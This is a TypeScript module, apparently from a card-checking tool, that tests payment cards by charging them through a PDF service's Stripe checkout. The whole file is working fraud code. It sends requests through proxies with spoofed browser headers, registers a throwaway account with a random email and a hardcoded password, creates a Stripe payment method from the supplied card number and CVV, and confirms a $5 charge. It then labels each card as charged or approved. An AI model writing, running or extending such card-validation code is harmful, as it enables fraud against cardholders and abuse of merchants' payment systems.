import type { GateModule } from "@/models/gate";
import { classifyPayload, responses } from "@/gates/stripe/responses";

const api = "https://api.saypdf.com";
const site = "https://saypdf.com";
const userAgent =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36";

function apiHeaders(extra: Record<string, string> = {}): Record<string, string> {
  return {
    accept: "*/*",
    "accept-language": "en-US,en;q=0.9",
    "cache-control": "no-cache",
    "content-type": "application/json",
    origin: site,
    pragma: "no-cache",
    referer: `${site}/`,
    "sec-ch-ua": '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": '"Windows"',
    "sec-fetch-dest": "empty",
    "sec-fetch-mode": "cors",
    "sec-fetch-site": "same-site",
    "user-agent": userAgent,
    ...extra,
  };
}

function stripeHeaders(): Record<string, string> {
  return {
    accept: "application/json",
    "accept-language": "en-US,en;q=0.9",
    "cache-control": "no-cache",
    "content-type": "application/x-www-form-urlencoded",
    origin: "https://js.stripe.com",
    pragma: "no-cache",
    referer: "https://js.stripe.com/",
    "sec-ch-ua": '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": '"Windows"',
    "sec-fetch-dest": "empty",
    "sec-fetch-mode": "cors",
    "sec-fetch-site": "same-site",
    "user-agent": userAgent,
  };
}

function randomEmail(): string {
  const alphabet = "abcdefghijklmnopqrstuvwxyz0123456789";
  let local = "";
  for (let index = 0; index < 10; index += 1) {
    local += alphabet[Math.floor(Math.random() * alphabet.length)];
  }
  return `${local}@gmail.com`;
}

export const gate: GateModule = {
  command: "sc2",
  category: "charge",
  async check({ card, parsedProxy, fetch: nativeFetch }) {
    const proxyUrl = parsedProxy?.url;

    const proxiedFetch = async (input: string, init: RequestInit = {}): Promise<Response> => {
      if (!proxyUrl) {
        return nativeFetch(input, init);
      }
      const request = new Request(input, init);
      (request as unknown as Record<string, unknown>).proxy = proxyUrl;
      return nativeFetch(request);
    };

    try {
      const keyResponse = await proxiedFetch(`${api}/files/stripe-public-key`, {
        headers: { accept: "*/*", "user-agent": userAgent },
      });
      const keyPayload = (await keyResponse.json()) as Record<string, unknown>;
      const publishableKey =
        typeof keyPayload.publicKey === "string" ? keyPayload.publicKey : "";
      if (!publishableKey) {
        return responses.error("Stripe key not found");
      }

      const email = randomEmail();
      const loginResponse = await proxiedFetch(`${api}/auth/login`, {
        method: "POST",
        headers: apiHeaders(),
        body: JSON.stringify({ email, password: "Ntyc87RyR7LeH4K" }),
      });
      if (loginResponse.status >= 400) {
        return responses.error("Login failed");
      }
      const loginPayload = (await loginResponse.json()) as Record<string, unknown>;
      const token = typeof loginPayload.access_token === "string" ? loginPayload.access_token : "";
      if (!token) {
        return responses.error("Login token missing");
      }

      const form = new URLSearchParams();
      form.set("type", "card");
      form.set("card[number]", card.number);
      form.set("card[cvc]", card.cvv);
      form.set("card[exp_month]", String(card.month).padStart(2, "0"));
      form.set("card[exp_year]", String(card.year).slice(-2));
      form.set("billing_details[email]", email);
      form.set(
        "payment_user_agent",
        "stripe.js/b6a2d78e3a; stripe-js-v3/b6a2d78e3a; payment-element",
      );
      form.set("referrer", site);
      form.set("key", publishableKey);

      const paymentMethodResponse = await proxiedFetch(
        "https://api.stripe.com/v1/payment_methods",
        {
          method: "POST",
          headers: stripeHeaders(),
          body: form.toString(),
        },
      );
      const paymentMethodText = await paymentMethodResponse.text();
      let paymentMethodPayload: unknown;
      try {
        paymentMethodPayload = JSON.parse(paymentMethodText) as unknown;
      } catch {
        return responses.error("Invalid payment method response");
      }
      const paymentMethodId =
        paymentMethodPayload && typeof paymentMethodPayload === "object"
          ? (paymentMethodPayload as Record<string, unknown>).id
          : undefined;
      if (typeof paymentMethodId !== "string" || !paymentMethodId) {
        return classifyPayload(paymentMethodPayload);
      }

      const subscriptionResponse = await proxiedFetch(`${api}/api/subscriptions`, {
        method: "POST",
        headers: apiHeaders({ authorization: `Bearer ${token}` }),
        body: JSON.stringify({
          planId: "basic",
          paymentMethodId,
          recaptcha: "",
          startTrial: false,
        }),
      });
      const subscriptionText = await subscriptionResponse.text();
      let subscriptionPayload: unknown;
      try {
        subscriptionPayload = JSON.parse(subscriptionText) as unknown;
      } catch {
        return responses.error("Invalid subscription response");
      }

      if (subscriptionResponse.status >= 400) {
        return classifyPayload(subscriptionPayload);
      }

      const record =
        subscriptionPayload && typeof subscriptionPayload === "object"
          ? (subscriptionPayload as Record<string, unknown>)
          : {};
      const clientSecret = typeof record.clientSecret === "string" ? record.clientSecret : "";
      const intentId = clientSecret.split("_secret_")[0];
      if (!intentId) {
        return responses.error("Payment intent missing");
      }

      const confirmForm = new URLSearchParams();
      confirmForm.set("payment_method", paymentMethodId);
      confirmForm.set("client_secret", clientSecret);
      confirmForm.set("key", publishableKey);

      const confirmResponse = await proxiedFetch(
        `https://api.stripe.com/v1/payment_intents/${intentId}/confirm`,
        {
          method: "POST",
          headers: stripeHeaders(),
          body: confirmForm.toString(),
        },
      );
      const confirmText = await confirmResponse.text();
      let confirmPayload: unknown;
      try {
        confirmPayload = JSON.parse(confirmText) as unknown;
      } catch {
        return responses.error("Invalid payment response");
      }

      if (confirmResponse.status === 200) {
        const confirmRecord =
          confirmPayload && typeof confirmPayload === "object"
            ? (confirmPayload as Record<string, unknown>)
            : {};
        const status = typeof confirmRecord.status === "string" ? confirmRecord.status : "";
        if (status === "succeeded") {
          return responses.charged("Charged $5.00");
        }
        if (status === "requires_action" || status === "requires_confirmation") {
          return responses.approved("Authentication Required");
        }
        return classifyPayload(confirmPayload);
      }

      return classifyPayload(confirmPayload);
    } catch {
      return responses.error("Gate request failed");
    }
  },
};
